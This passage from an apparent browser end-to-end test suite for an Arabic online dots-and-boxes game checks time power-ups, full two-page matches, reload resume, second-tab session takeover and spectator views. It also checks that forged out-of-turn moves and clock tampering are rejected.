  for (let i = 0; i < 60 && typeof room().clock?.startedAt !== 'number'; i++) await sleep(250);
  return { A, B, pa, pb, code, rtdb, room, close: async () => { await B.close(); await A.close(); } };
}
const N3 = 3, LINES3 = [];
for (let r = 0; r < N3; r++) for (let c = 0; c < N3; c++) {
  if (c < N3 - 1) LINES3.push([r, c, r, c + 1]);
  if (r < N3 - 1) LINES3.push([r, c, r + 1, c]);
}
// صور للنظر بالعين: JAZAM_SHOTS=مجلد
const shot = (p, name) => (process.env.JAZAM_SHOTS ? p.screenshot({ path: path.join(process.env.JAZAM_SHOTS, name) }).catch(() => {}) : null);
async function clickLine(page, [r1, c1, r2, c2]) {
  await page.evaluate(() => document.querySelector('canvas').scrollIntoView({ block: 'center' }));   // الجوال: أسفل اللوحة تحت حدّ الشاشة
  const box = await (await page.$('canvas')).boundingBox();
  const f = i => 0.12 + 0.76 * i / (N3 - 1);
  await page.mouse.click(box.x + box.width * f((c1 + c2) / 2), box.y + box.height * f((r1 + r2) / 2));
}

// 3.8أ: أدوات الوقت بالنقر، ثم صفحة معدّلة (كود اللعبة نفسه يُستدعى من الـconsole) تلعب في غير دورها وتصفّر وقت الخصم
scenario('online-duo-judge', async () => {
  const r = suite('3.8أ متصفح: أدوات الوقت مع قيدها بلا رفض، وخط في غير الدور لا يُرسم عند الخصم ويُبلَّغ عنه، ووقت الخصم لا يُصفَّر، والمباراة تكمل بين الصفحتين');
  const W = await duoPages(browser);
  const { pa, pb, room, rtdb, code } = W;
  // استدعاء كود الصفحة نفسه (بلا eval — السياسة تمنعه): قيد يُرسل، أو صاحب الدور
  const push = (p, u) => p.evaluate(async (u) => { const v = new URL(document.querySelector('script[type=module]').src).searchParams.get('v'); return (await import('/jazma/js/firebase.js?v=' + v)).onlineManager.pushTurn(u); }, u).catch(e => 'ERR ' + e.message.slice(0, 160));
  const turnOf = (p) => p.evaluate(async () => { const v = new URL(document.querySelector('script[type=module]').src).searchParams.get('v'); return (await import('/jazma/js/core/state.js?v=' + v)).state.currentPlayer; });
  const lines = (p) => p.evaluate(async () => { const v = new URL(document.querySelector('script[type=module]').src).searchParams.get('v'); return [...(await import('/jazma/js/core/state.js?v=' + v)).state.lines]; });
  const K = ([a, b, c, d]) => `${a},${b}-${c},${d}`;
  try {
    const X = Number(room().clock.currentPlayer), px = X === 1 ? pa : pb, py = X === 1 ? pb : pa, Y = X === 1 ? 2 : 1, uidX = X === 1 ? 'userA' : 'userB';
    // ── أدوات الوقت بالنقر ──
    rtdb.root.users[uidX].coins = 40; rtdb.notify?.(); const d0 = (rtdb.denied || []).length;
    const shop = (p, i) => p.evaluate((i) => { const b = document.querySelectorAll('#inventory-bar .shop-btn')[i]; b && b.click(); return !!b && !b.classList.contains('disabled'); }, i);
    const n0 = () => Object.keys(room().moves).length;
    r.ok(await shop(px, 0), 'زر شراء الوقت فعّال في دوري'); for (let i = 0; i < 40 && n0() < 1; i++) await sleep(100);
    const c1 = JSON.parse(JSON.stringify(room().clock));
    r.ok(room().moves['0000']?.pw === '+time_extend' && c1.m === '0000' && c1.banks[X] > 110 && c1.banks[X] <= 125, `شراء الوقت: القيد والساعة (${JSON.stringify({ m: room().moves['0000'], b: c1.banks })})`);
    await shop(px, 1); for (let i = 0; i < 40 && n0() < 2; i++) await sleep(100); await sleep(300);
    const invAt = (p, n) => p.evaluate(async (n) => { const v = new URL(document.querySelector('script[type=module]').src).searchParams.get('v'); const m = await import('/jazma/js/core/powers.js?v=' + v); return [m.hasPower(n, 'time_reduce'), m.hasPower(n, 'water')].join(); }, n);
    r.ok(await invAt(py, X) === 'true,false', `أداة اشتراها خصمي تظهر عنده على شاشتي (${await invAt(py, X)})`);
    await px.evaluate(() => document.querySelector('#inventory-bar .inv-slot.filled')?.click()); for (let i = 0; i < 40 && n0() < 3; i++) await sleep(100); await sleep(300);
    r.ok(room().moves['0001']?.pw === '+time_reduce' && room().moves['0002']?.pw === 'time_reduce' && room().clock.banks[Y] === 115, `القصّ: من بنك الخصم 5 (${JSON.stringify(room().clock.banks)} ${JSON.stringify(Object.values(room().moves).map(m => m.pw))})`);
    await sleep(300); r.ok(await invAt(py, X) === 'false,false', 'وتختفي حين يستعملها');
    r.ok((rtdb.denied || []).length === d0, `الأدوات بلا رفض من القواعد (${JSON.stringify((rtdb.denied || []).slice(d0, d0 + 2))})`);
    // ── خط قانوني، ثم خطّ ثانٍ لي في دور خصمي ──
    await clickLine(px, LINES3[0]); for (let i = 0; i < 40 && n0() < 4; i++) await sleep(100); await sleep(500);
    r.ok((await lines(py)).join() === K(LINES3[0]), `الخط القانوني عند الخصم (${await lines(py)})`);
    const forged = await push(px, { key: K(LINES3[8]), nextTurn: X });
    await sleep(900);
    const toast = await py.evaluate(() => document.body.innerText.includes('في غير دوره'));
    r.ok(forged === true && n0() === 5 && (await lines(py)).length === 1 && toast, `وصل السجل ولم يُرسم عند الخصم، وعرف به (${JSON.stringify({ forged, n: n0(), l: await lines(py), toast })})`);
    const turnY = await turnOf(py);
    r.ok(turnY === Y, `الدور بقي للخصم (${turnY})`);
    if (process.env.JAZAM_SHOTS) await shot(py, 'judge-toast.png');
    // ── تصفير وقت الخصم ──
    const zero = await push(px, { key: '__pw__', pw: 'time_reduce', tool: { seat: Y, value: 0 } });
    const before = room().clock.banks[Y];
    r.ok(before > 100, `وقت الخصم لم يُصفَّر (${before}، ${zero})`);
    // ── خط رُسم على لوحتي ثم رُفض نهائياً: يُمحى، ويُرسم مكانه لاحقاً (undoLine — اللوحة الحقيقية) ──
    const undo = await py.evaluate(async ([k, by]) => { const v = new URL(document.querySelector('script[type=module]').src).searchParams.get('v');
      const b = await import('/jazma/js/ui/boardRenderer.js?v=' + v), { state } = await import('/jazma/js/core/state.js?v=' + v), { config } = await import('/jazma/js/config/config.js?v=' + v), cp = state.currentPlayer;
      b.applyOnlineMove(k, config, cp, by, null, false); const on = state.lines.has(k); const u = b.undoLine(k); await new Promise(r => setTimeout(r, 400)); state.currentPlayer = cp;
      return [on, u, state.lines.has(k), b.undoLine(k)].join(); }, [K(LINES3[8]), Y]).catch(e => 'ERR ' + e.message.slice(0, 200));
    r.ok(undo === 'true,true,false,false', `الخط المرفوض يُمحى من اللوحة (${undo})`);
    // ── المباراة تكمل بالنقر حتى آخر خط ──
    let guard = 0;
    while (room().status === 'playing' && guard++ < 40) {
      const drawn = new Set(await lines(py)), next = LINES3.find(l => !drawn.has(K(l))); if (!next) break;
      const s = await turnOf(py), n = drawn.size;
      for (const p of [px, py]) await p.evaluate(() => document.querySelectorAll('.power-tut-overlay .ptc-btn').forEach(b => b.click())).catch(() => {});
      await clickLine(s === X ? px : py, next);
      for (let i = 0; i < 25 && (await lines(py)).length === n; i++) await sleep(100);
      await sleep(300);
    }
    await sleep(1500);
    const lx = (await lines(px)).sort().join(), ly = (await lines(py)).sort().join();
    r.ok(room().status === 'finished' && room().result?.reason === 'natural' && lx === ly && ly.split(',').length > 20, `اكتملت اللوحة نفسها عند الاثنين بنهاية طبيعية (${JSON.stringify(room().result)})`);
    await settleNoViolations(r, py, X === 1 ? W.B.log : W.A.log, 'الخصم');
  } finally { await W.close(); }
});

scenario('online-duo-wiring', async () => {
  const r = suite('3.6أ متصفح: مباراة ثنائية كاملة بين صفحتين بالنقر — كل حركة مع الدور والساعة، والأخيرة تكتب النتيجة الطبيعية (main.js وboardRenderer.js الحقيقيان)');
  const W = await duoPages(browser);
  const { pa, pb, room } = W;
  try {
    r.ok(typeof room().clock?.startedAt === 'number' && room().status === 'playing', `بدأت المباراة وساعتها (${JSON.stringify({ st: room().status, c: room().clock && Object.keys(room().clock) })})`);
    let clockFollows = true, stuck = '';
    for (let step = 0; step < LINES3.length && room().status === 'playing'; step++) {
      const rm = room(), moves = rm.moves || {}, n0 = Object.keys(moves).length;
      const drawn = new Set(Object.values(moves).map(m => m && m.key));
      const next = LINES3.find(([a, b, c, d]) => !drawn.has(`${a},${b}-${c},${d}`));
      if (!next) break;
      const seat = Number(rm.clock?.currentPlayer ?? rm.turn ?? 1);
      await sleep(350);   // الصفحة الأخرى طبّقت الحركة السابقة (دورها عندها)
      // بطاقة "قدرة جديدة!" (أول سمكة يربحها اللاعب) تغطي اللوحة — نغلقها كما يفعل اللاعب
      const dismiss = (p) => p.evaluate(() => document.querySelectorAll('.power-tut-overlay .ptc-btn').forEach(b => b.click())).catch(() => {});
      let ok = false;
      for (let attempt = 0; attempt < 2 && !ok; attempt++) {
        await dismiss(pa); await dismiss(pb); if (attempt) await sleep(400);
        await clickLine(seat === 1 ? pa : pb, next);
        for (let i = 0; i < 30 && !ok; i++) { await sleep(100); ok = Object.keys(room().moves || {}).length > n0; }
      }
      if (!ok) {
        const probe = async (p) => p.evaluate(async () => { const v = new URL(document.querySelector('script[type=module]').src).searchParams.get('v');
          const m = await import('/jazma/js/core/state.js?v=' + v); return { cp: m.state.currentPlayer, n: m.state.lines.size, fin: m.state.gameFinished,
            top: (() => { const c = document.querySelector('canvas').getBoundingClientRect(); const e = document.elementFromPoint(c.x + c.width * 0.12, c.y + c.height * 0.88); return e && (e.id || e.className || e.tagName); })() }; }).catch(e => String(e).slice(0, 120));
        stuck = `الحركة ${step + 1} (${next}) من المقعد ${seat} لم تصل — ${JSON.stringify({ turn: room().turn, cp: room().clock?.currentPlayer, A: await probe(pa), B: await probe(pb) })}`; break;
      }
      const after = room(), last = (after.moves || {})[Object.keys(after.moves).sort().pop()] || {};
      // الدور انتقل: الساعة معه في الكتابة نفسها (clock: turnMoved) — إلا الأخيرة (النتيجة)
      if (after.status === 'playing' && typeof last.nextTurn === 'number' && last.nextTurn !== seat && Number(after.clock?.currentPlayer) !== last.nextTurn) clockFollows = false;
    }
    r.ok(!stuck, stuck || 'كل الحركات وصلت');
    const rm = room(), res = rm.result || {};
    const sum = Object.values(res.scores || {}).reduce((a, b) => a + Number(b), 0);
    r.ok(Object.keys(rm.moves || {}).length === LINES3.length && rm.status === 'finished' && res.reason === 'natural' && sum === 4,
      `النهاية الطبيعية من الحركة الأخيرة: ${JSON.stringify({ moves: Object.keys(rm.moves || {}).length, st: rm.status, res })}`);
    r.ok(clockFollows, 'الساعة انتقلت مع الدور في كل حركة نقلته');
    // الحركة الأخيرة تنتظر قبولها (settleFinal) عند صاحبها وحده؛ وتهيئة الساعة: المضيف يكتبها، والمنضمّ يجهّز الاحتياط بعد 6 ثوانٍ
    const sa = await spied(pa), sb = await spied(pb);
    const lastBy = Number((((rm.moves || {})[Object.keys(rm.moves || {}).sort().pop()]) || {}).by);
    const mine = lastBy === 1 ? sa : sb, other = lastBy === 1 ? sb : sa;
    r.ok((mine.settleFinal || []).length === 1 && (other.settleFinal || []).length === 0,
      `الحركة الأخيرة انتظرت قبولها عند صاحبها (المقعد ${lastBy}): ${(mine.settleFinal || []).length}/${(other.settleFinal || []).length}`);
    const ec = (sb.ensureClock || [])[0] || [];
    r.ok((sa.initClock || []).length === 1 && (sb.initClock || []).length === 0 && (sb.ensureClock || []).length === 1
      && ec[1] === 1 && ec[0] && ec[0][1] === ec[0][2] && ec[0][1] > 0 && ec[2] >= 6000,
      `الساعة: المضيف يهيّئها والمنضمّ يجهّز الاحتياط (${JSON.stringify({ init: sa.initClock, ensure: sb.ensureClock })})`);
    await sleep(1500);
    const ended = async (p) => p.evaluate(() => { const w = document.getElementById('winner-screen'); return !!w && !w.classList.contains('hidden'); });
    r.ok(await ended(pa) && await ended(pb), 'الصفحتان أظهرتا النهاية');
    await settleNoViolations(r, pa, W.A.log, 'أحمد');
  } finally { await W.close(); }
});

// الغرفة كما هي في القاعدة، ومعها قيود اللعب من سجلها (3.8أ: log/<الكود> خارج الغرفة)
function roomWithLog(rtdb, code) {
  const root = rtdb.root || {}, rm = (root.rooms || {})[code] || {}, lg = (root.log || {})[code] || {};
  return { ...rm, moves: Object.fromEntries(Object.entries(lg).filter(([k]) => /^\d{4}$/.test(k))) };
}
// 3.6ب: حركة واحدة بالنقر من صاحب الدور (pages: مقعد ← صفحته) — true إن وصلت الخادم
async function playOne(room, pages) {
  const rm = room(), moves = rm.moves || {}, n0 = Object.keys(moves).length;
  const drawn = new Set(Object.values(moves).map(m => m && m.key));
  const next = LINES3.find(([a, b, c, d]) => !drawn.has(`${a},${b}-${c},${d}`));
  if (!next || rm.status !== 'playing') return false;
  const seat = Number(rm.clock?.currentPlayer ?? rm.turn ?? 1);
  await sleep(350);
  const dismiss = (p) => p.evaluate(() => document.querySelectorAll('.power-tut-overlay .ptc-btn').forEach(b => b.click())).catch(() => {});
  for (let attempt = 0; attempt < 2; attempt++) {
    for (const p of Object.values(pages)) await dismiss(p);
    if (attempt) await sleep(400);
    await clickLine(pages[seat], next);
    for (let i = 0; i < 30; i++) { await sleep(100); if (Object.keys(room().moves || {}).length > n0) return true; }
  }
  return false;
}
const pageState = (p) => p.evaluate(async () => {
  const v = new URL(document.querySelector('script[type=module]').src).searchParams.get('v');
  const st = await import('/jazma/js/core/state.js?v=' + v), fb = await import('/jazma/js/firebase.js?v=' + v);
  return { lines: st.state.lines.size, cp: st.state.currentPlayer, fin: st.state.gameFinished, sess: fb.pageSession() };
});
// نافذة (السؤال أو الصفحة المتوقفة): نصّها، وثابتة في الشاشة فوق كل شيء
const modalState = (p, id) => p.evaluate((id) => {
  const el = document.getElementById(id); if (!el) return { exists: false };
  const cs = getComputedStyle(el), box = el.querySelector('.jz-modal-box'), b = box.getBoundingClientRect();
  const top = document.elementFromPoint(b.x + b.width / 2, b.y + b.height / 2);
  return { exists: true, text: el.textContent, pos: cs.position, z: Number(cs.zIndex), onTop: !!top && el.contains(top), inView: b.y >= 0 && b.bottom <= innerHeight && b.width > 200 };
}, id);

// 3.6ب (قرار 2026-12-16): ما تراه الصفحة من أول لحظة — مراقب يُزرع قبل سكربتاتها: هل ظهرت القائمة بلا غطاء؟ هل ظهر سؤال؟
// ومراحل غطاء الرجوع (معتم ثم مغبّش ثم يزول)
const watchResume = (p) => p.addInitScript(() => {
  const seen = window.__rs = { bare: [], asked: false, phases: [] };
  const look = () => {
    const D = document; if (!D.body) return;
    const cv = D.getElementById('resume-cover');
    const ph = !cv ? 'none' : cv.classList.contains('jz-cover-out') ? 'out' : cv.classList.contains('jz-cover-see') ? 'see' : 'solid';
    if (seen.phases[seen.phases.length - 1] !== ph) seen.phases.push(ph);
    // شاشة الدخول والقائمة: مرسومتان فعلاً (لا hidden ولا display:none ولا visibility:hidden — علامة <head> من bootHint.js) بلا غطاء
    for (const id of ['auth-screen', 'setup-screen']) {
      const e = D.getElementById(id);
      if (!e || e.classList.contains('hidden')) continue;
      const cs = getComputedStyle(e);
      if (cs.display !== 'none' && cs.visibility !== 'hidden' && (!cv || ph === 'out')) seen.bare.push(id + '@' + (performance.now() | 0));
    }
    if (D.getElementById('jz-choice')) seen.asked = true;
  };
  new MutationObserver(look).observe(document, { subtree: true, childList: true, attributes: true, attributeFilter: ['class'] });
});
const coverState = (p) => p.evaluate(() => {
  const cv = document.getElementById('resume-cover'); if (!cv) return { exists: false };
  const cs = getComputedStyle(cv), b = cv.getBoundingClientRect(), canvas = document.querySelector('canvas');
  const cb = canvas && canvas.getBoundingClientRect();
  const top = cb ? document.elementFromPoint(cb.x + cb.width / 2, cb.y + cb.height / 2) : null;
  return { exists: true, text: cv.textContent, pos: cs.position, z: Number(cs.zIndex), blur: cs.backdropFilter || cs.webkitBackdropFilter || '',
    bg: cs.backgroundColor, full: b.width >= innerWidth - 1 && b.height >= innerHeight - 1, overBoard: !!top && cv.contains(top), see: cv.classList.contains('jz-cover-see') };
});

scenario('online-duo-reload-resume', async () => {
  const r = suite('3.6ب متصفح (قرار 2026-12-16): تحديث الصفحة وسط المباراة — لا شاشة دخول ولا قائمة من أول رسم ولا سؤال: غطاء "جاري الرجوع"، واللوحة من السجل مغبّشة تحته لحظةً ثم يزول، وتكمل بالنقر حتى النهاية الطبيعية');
  const W = await duoPages(browser);
  const { pa, pb, room, code, rtdb } = W;
  try {
    for (let i = 0; i < 3; i++) await playOne(room, { 1: pa, 2: pb });
    const n0 = Object.keys(room().moves || {}).length;
    r.ok(n0 >= 3, `حركات قبل التحديث: ${n0}`);
    await watchResume(pa);
    await pa.reload();
    // مرحلة "مغبّش": اللوحة جاهزة تحت الغطاء — نلتقطها (فوق اللوحة كلها، بتغبيش) ونصوّرها
    let cs = { exists: false };
    for (let i = 0; i < 400 && !(cs.exists && cs.see); i++) { cs = await coverState(pa).catch(() => ({ exists: false })); if (!(cs.exists && cs.see)) await sleep(25); }
    r.ok(cs.exists && cs.see && /جاري الرجوع للمباراة/.test(cs.text || '') && cs.pos === 'fixed' && cs.full && cs.overBoard && /blur/.test(cs.blur),
      `اللوحة مغبّشة تحت "جاري الرجوع": ${JSON.stringify(cs)}`);
    await pa.screenshot({ path: '/tmp/claude-0/-home-claude/bc9b0d3a-c72e-5e92-a60e-04665bbf71c7/scratchpad/resume_blur.png' }).catch(() => {});
    await pa.waitForSelector('#resume-cover', { state: 'detached', timeout: 8000 });
    const rs = await pa.evaluate(() => window.__rs);
    r.ok(!rs.asked && rs.bare.length === 0 && rs.phases.join('>') === 'none>solid>see>out>none',
      `بلا سؤال، ولا شاشة دخول أو قائمة مرسومة بلا غطاء من أول لحظة، والغطاء معتم ثم مغبّش ثم زال: ${JSON.stringify(rs)}`);
    await sleep(1000);
    const st = await pageState(pa);
    r.ok(st.lines === n0 && !st.fin, `اللوحة من السجل: ${st.lines} خطاً (الخادم ${n0})`);
    r.ok(rtdb.root.users.userA.session.id === st.sess && rtdb.root.live[code][1]?.s === st.sess, 'الجلسة والنبض للصفحة بعد التحديث');
    let ok = true;
    for (let i = 0; i < LINES3.length && room().status === 'playing' && ok; i++) ok = await playOne(room, { 1: pa, 2: pb });
    const rm = room();
    r.ok(rm.status === 'finished' && rm.result?.reason === 'natural' && Object.keys(rm.moves || {}).length === LINES3.length && !rm.away,
      `أكملت حتى النهاية الطبيعية: ${JSON.stringify({ st: rm.status, res: rm.result?.reason, n: Object.keys(rm.moves || {}).length, away: rm.away || null })}`);
    await sleep(1500);
    const ended = async (p) => p.evaluate(() => { const w = document.getElementById('winner-screen'); return !!w && !w.classList.contains('hidden'); });
    r.ok(await ended(pa) && await ended(pb), 'الصفحتان أظهرتا النهاية');
    const ptr = rtdb.root.users.userA.match, hist = Object.values(rtdb.root.users.userA.stats?.online?.userB?.history || {});
    r.ok(!ptr && hist.length === 1, `النتيجة في مدخل الخسارة المؤقتة نفسه والمؤشر مُحي (${JSON.stringify({ ptr: ptr || null, hist })})`);
    await settleNoViolations(r, pa, W.A.log, 'أحمد');
  } finally { await W.close(); }
});

scenario('online-duo-second-tab', async () => {
  const r = suite('3.6ب متصفح: الحساب نفسه في نافذة ثانية والمباراة تُلعب — "انقلها هنا؟" فوق غطاء؛ نعم: الأولى "حسابك مفتوح في مكان آخر" فوق كل شيء، والثانية تكمل بلا غياب');
  const W = await duoPages(browser);
  const { pa, pb, room, code, rtdb } = W;
  let A2 = null;
  try {
    for (let i = 0; i < 2; i++) await playOne(room, { 1: pa, 2: pb });
    const s1 = (await pageState(pa)).sess;
    A2 = await makeContext(browser, { uid: 'userA', shared: rtdb });
    const pa2 = await A2.context.newPage();
    await guestLogin(pa2, A2.log);
    await pa2.waitForSelector('#jz-choice', { state: 'visible', timeout: 20000 });
    const q = await modalState(pa2, 'jz-choice');
    r.ok(/في مكان آخر/.test(q.text || '') && /انقلها هنا/.test(q.text || '') && q.onTop, `السؤال فوق كل شيء: "${(q.text || '').slice(0, 90)}"`);
    const c2 = await coverState(pa2);
    r.ok(c2.exists && !c2.see && /مباراتك تُلعب في مكان آخر/.test(c2.text || '') && c2.full && c2.z < q.z, `تحت السؤال غطاء معتم لا القائمة: ${JSON.stringify(c2)}`);
    await sleep(1500);
    r.ok(rtdb.root.users.userA.session.id === s1 && rtdb.root.live[code][1]?.s === s1, 'قبل الجواب: الجلسة والنبض للأولى');
    let awaySeen = false;
    const watch = setInterval(() => { if (room().away && room().away[1]) awaySeen = true; }, 200);
    await pa2.click('#jz-choice .jz-btn-primary');
    await pa.waitForSelector('#session-lost', { state: 'visible', timeout: 15000 });
    const o = await modalState(pa, 'session-lost');
    r.ok(/حسابك مفتوح في مكان آخر/.test(o.text || '') && /العب هنا/.test(o.text || '') && o.pos === 'fixed' && o.onTop && o.inView && o.z >= 100000,
      `الأولى متوقفة: ${JSON.stringify({ ...o, text: (o.text || '').slice(0, 40) })}`);
    await pa2.waitForSelector('canvas', { state: 'visible', timeout: 15000 });
    await pa2.waitForSelector('#resume-cover', { state: 'detached', timeout: 8000 });
    r.ok(!(await pa2.$('#jz-choice')), 'بعد "نعم": لا سؤال ثانٍ، والغطاء زال');
    await sleep(1500);
    const st = await pageState(pa2);
    r.ok(st.lines === Object.keys(room().moves || {}).length && rtdb.root.live[code][1]?.s === st.sess && rtdb.root.users.userA.session.id === st.sess,
      `الثانية بُنيت من السجل (${st.lines}) وتنبض بجلستها`);
    let ok = true;
    for (let i = 0; i < LINES3.length && room().status === 'playing' && ok; i++) ok = await playOne(room, { 1: pa2, 2: pb });
    clearInterval(watch);
    const rm = room();
    r.ok(rm.status === 'finished' && rm.result?.reason === 'natural' && !awaySeen, `أكملت الثانية حتى النهاية بلا غياب: ${JSON.stringify({ st: rm.status, res: rm.result?.reason, awaySeen })}`);
    await settleNoViolations(r, pa2, A2.log, 'أحمد (الثانية)');
  } finally { if (A2) await A2.close(); await W.close(); }
});

// ── 2أ (المرحلة 2): المشاهد في Chromium الحقيقي فوق القواعد المنشورة — حضوره "يشاهد" بكود المباراة (ما يقرؤه أصدقاؤه
// فيظهر زر "شاهد")، وأدوات اللاعبين مخفية أثناء المباراة (قرار 2)؛ وحين ينسحب أحد اللاعبين: "متصل" بلا كود والأدوات تُكشف ──
scenario('online-duo-spectator-presence', async () => {
  const r = suite('2أ متصفح: المشاهد "👁️ يشاهد" بكود المباراة في حضوره، وأدوات اللاعبين مخفية حتى النهاية، وانسحاب لاعب: "متصل" بلا كود والأدوات تُكشف');
  const W = await duoPages(browser);
  const { pa, pb, room, code, rtdb } = W;
  let C = null;
  try {
    for (let i = 0; i < 2; i++) await playOne(room, { 1: pa, 2: pb });
    C = await makeContext(browser, { uid: 'userC', shared: rtdb });
    const pc = await C.context.newPage();
    await guestLogin(pc, C.log);
    await pc.evaluate(() => [...document.querySelectorAll('#mode-cards .mode-card')].find(c => c.textContent.includes('أونلاين'))?.click());
    // 2ب (2.4): من شاشة "👁️ مباريات جارية" (الفهرس الذي أدرجه اللاعبان حين بدأت ساعتهما)
    await pc.waitForSelector('#live-matches-btn', { state: 'visible', timeout: 8000 });
    await pc.click('#live-matches-btn');
    await pc.waitForSelector(`.live-card[data-code="${code}"]`, { state: 'visible', timeout: 15000 });
    const card = await pc.evaluate((c) => document.querySelector(`.live-card[data-code="${c}"]`)?.textContent || '', code);
    r.ok(/ثنائي/.test(card) && /3×3|4×4|5×5|\d×\d/.test(card), `بطاقة المباراة في الشاشة: "${card}"`);
    await pc.click(`.live-card[data-code="${code}"]`);
    await pc.waitForSelector('canvas', { state: 'visible', timeout: 15000 });
    const presC = () => (rtdb.root.users && rtdb.root.users.userC && rtdb.root.users.userC.presence) || {};
    for (let i = 0; i < 40 && presC().state !== 'watching'; i++) await sleep(150);
    r.ok(presC().state === 'watching' && presC().c === code, `حضور المشاهد "يشاهد" بكود المباراة: ${JSON.stringify({ s: presC().state, c: presC().c === code })}`);
    r.ok(!!(room().spectators && room().spectators.userC), 'خانة المشاهد في الغرفة');
    const presA = () => rtdb.root.users.userA.presence || {};
    r.ok(presA().state === 'playing' && presA().c === code, `اللاعب "في مباراة" بكودها: ${JSON.stringify({ s: presA().state, c: presA().c === code })}`);
    await sleep(1500);
    const inv = await pc.evaluate(() => ({ text: document.getElementById('inventory-bar')?.textContent || '', slots: document.querySelectorAll('#inventory-bar .inv-slot').length }));
    r.ok(/تُكشف بعد نهاية المباراة/.test(inv.text) && inv.slots === 0, `أدوات اللاعبين مخفية أثناء المباراة: ${JSON.stringify(inv)}`);
    // باسل ينسحب بزر الخروج
    pb.once('dialog', d => d.accept());
    await pb.click('#restart');
    for (let i = 0; i < 60 && room().status !== 'finished'; i++) await sleep(150);
    for (let i = 0; i < 40 && presC().state !== 'online'; i++) await sleep(150);
    r.ok(room().status === 'finished' && presC().state === 'online' && presC().c == null, `انسحب باسل: المشاهد "متصل" بلا كود (${JSON.stringify(presC())})`);
    const inv2 = await pc.evaluate(() => document.getElementById('inventory-bar')?.textContent || '');
    r.ok(/👁️ أدوات اللاعبين/.test(inv2) && !/تُكشف/.test(inv2), `وأدوات اللاعبين تُكشف: "${inv2.slice(0, 50)}"`);
    // v39.1: نهاية بلا نافذة نتيجة (انسحاب) — تنبيه "انتهت المباراة" وحده يبقى للمشاهد
    const alertC = await pc.evaluate(() => ({ n: document.querySelectorAll('.end-alert').length, t: document.querySelector('.end-alert')?.textContent || '',
      win: !document.getElementById('winner-screen')?.classList.contains('hidden') }));
    r.ok(alertC.n === 1 && /العودة للقائمة/.test(alertC.t) && !alertC.win, `انسحاب: تنبيه واحد للمشاهد بلا نافذة نتيجة ${JSON.stringify(alertC)}`);
    await settleNoViolations(r, pc, C.log, 'كريم (المشاهد)');
    r.ok(C.log.console.length === 0, `console المشاهد بلا أخطاء (رفض قواعد أو غيره): ${C.log.console.slice(0, 3).join(' | ')}`);
    // (المنضمّ وحده يرى تحذير رفض عند انضمامه بذاكرة باردة: txnAsJoiner يعيدها دافئة — الخادم الوهمي يقيّم القواعد أولاً، 3.3ب-1)
    r.ok(!(C.log.denied || []).length, `لا رفض قواعد في console المشاهد: ${(C.log.denied || []).slice(0, 3).join(' | ')}`);
  } finally { if (C) await C.close(); await W.close(); }
});

// ── 2أ (قرار 2): مباراة تنتهي طبيعياً والمشاهد يتابع — أدوات اللاعبين تُكشف عنده مع آخر حركة، وحضوره "متصل" بلا كود ──
scenario('online-duo-spectator-natural-end', async () => {
  const r = suite('2أ متصفح: نهاية طبيعية والمشاهد يتابع — أدوات اللاعبين تُكشف مع آخر حركة، وحضوره "متصل" بلا كود؛ ونافذة النتيجة وحدها (v39.1) وزرّها يُخرجه للقائمة');
  const W = await duoPages(browser);
  const { pa, pb, room, code, rtdb } = W;
  let C = null;
  try {
    C = await makeContext(browser, { uid: 'userC', shared: rtdb });
    const pc = await C.context.newPage();
    await guestLogin(pc, C.log);
    await pc.evaluate(() => [...document.querySelectorAll('#mode-cards .mode-card')].find(c => c.textContent.includes('أونلاين'))?.click());
    await pc.waitForSelector('#room-code-input', { state: 'visible', timeout: 8000 });
    // 2ب (قرار 10-و): كود مباراة بدأت في خانة الانضمام — "بدأت — تشاهدها؟" ← نعم
    let asked = '';
    pc.once('dialog', d => { asked = d.message(); d.accept().catch(() => {}); });
    await pc.fill('#player-name-input', 'كريم');
    await pc.fill('#room-code-input', code);
    await pc.click('#join-room-btn');
    await pc.waitForSelector('canvas', { state: 'visible', timeout: 15000 });
    r.ok(/بدأت/.test(asked), `سُئل "بدأت — تشاهدها؟": "${asked}"`);
    await sleep(2000);
    let ok = true;
    for (let i = 0; i < LINES3.length && room().status === 'playing' && ok; i++) ok = await playOne(room, { 1: pa, 2: pb });
    r.ok(room().status === 'finished' && room().result?.reason === 'natural', `انتهت طبيعياً: ${JSON.stringify({ st: room().status, res: room().result?.reason })}`);
    const presC = () => (rtdb.root.users && rtdb.root.users.userC && rtdb.root.users.userC.presence) || {};
    for (let i = 0; i < 40 && presC().state !== 'online'; i++) await sleep(150);
    const inv = await pc.evaluate(() => document.getElementById('inventory-bar')?.textContent || '');
    r.ok(/👁️ أدوات اللاعبين/.test(inv) && !/تُكشف/.test(inv), `أدوات اللاعبين كُشفت للمشاهد: "${inv.slice(0, 50)}"`);
    r.ok(presC().state === 'online' && presC().c == null, `حضور المشاهد بعد النهاية "متصل" بلا كود: ${JSON.stringify(presC())}`);
    // v39.1 (فحصك 2026-12-22): نافذة النتيجة وحدها — لا تنبيه "انتهت المباراة" فوقها، وزرّها "العودة للقائمة"
    await sleep(4500);   // بعد مهلة انتظار النافذة (4 ثوانٍ) — لو كان التنبيه سيظهر لظهر
    const endC = await pc.evaluate(() => ({ alerts: document.querySelectorAll('.end-alert').length,
      win: !document.getElementById('winner-screen')?.classList.contains('hidden'),
      msg: document.getElementById('winner-message')?.textContent || '', btn: document.getElementById('play-again')?.textContent || '' }));
    r.ok(endC.win && endC.alerts === 0 && /فاز|تعادل/.test(endC.msg), `نافذة واحدة: النتيجة بلا تنبيه فوقها ${JSON.stringify(endC)}`);
    r.ok(/العودة للقائمة/.test(endC.btn), `زر نافذة النتيجة عند المشاهد "العودة للقائمة": "${endC.btn}"`);
    await pc.click('#play-again');
    await sleep(800);
    const outC = await pc.evaluate(() => { const vis = id => { const e = document.getElementById(id); return !!e && !e.classList.contains('hidden'); };
      return { setup: vis('setup-screen'), win: vis('winner-screen'), board: vis('board'), mute: vis('spectator-mute'), cnt: vis('spectator-count'),
        btn: document.getElementById('play-again')?.textContent || '', alerts: document.querySelectorAll('.end-alert').length }; });
    r.ok(outC.setup && !outC.win && !outC.board && !outC.mute && !outC.cnt && outC.alerts === 0,
      `نقر الزر: القائمة الرئيسية، بلا لوحة ولا زر كتم ولا عدّاد ${JSON.stringify(outC)}`);
    r.ok(!/العودة للقائمة/.test(outC.btn), `ونصّ الزر عاد لأصله للمباريات التالية: "${outC.btn}"`);
    r.ok(presC().state === 'online' && room().spectators?.userC == null, `بعد الخروج: "متصل" وخانته في الغرفة ممحوّة ${JSON.stringify({ p: presC().state, sp: room().spectators })}`);
    await settleNoViolations(r, pc, C.log, 'كريم (المشاهد)');
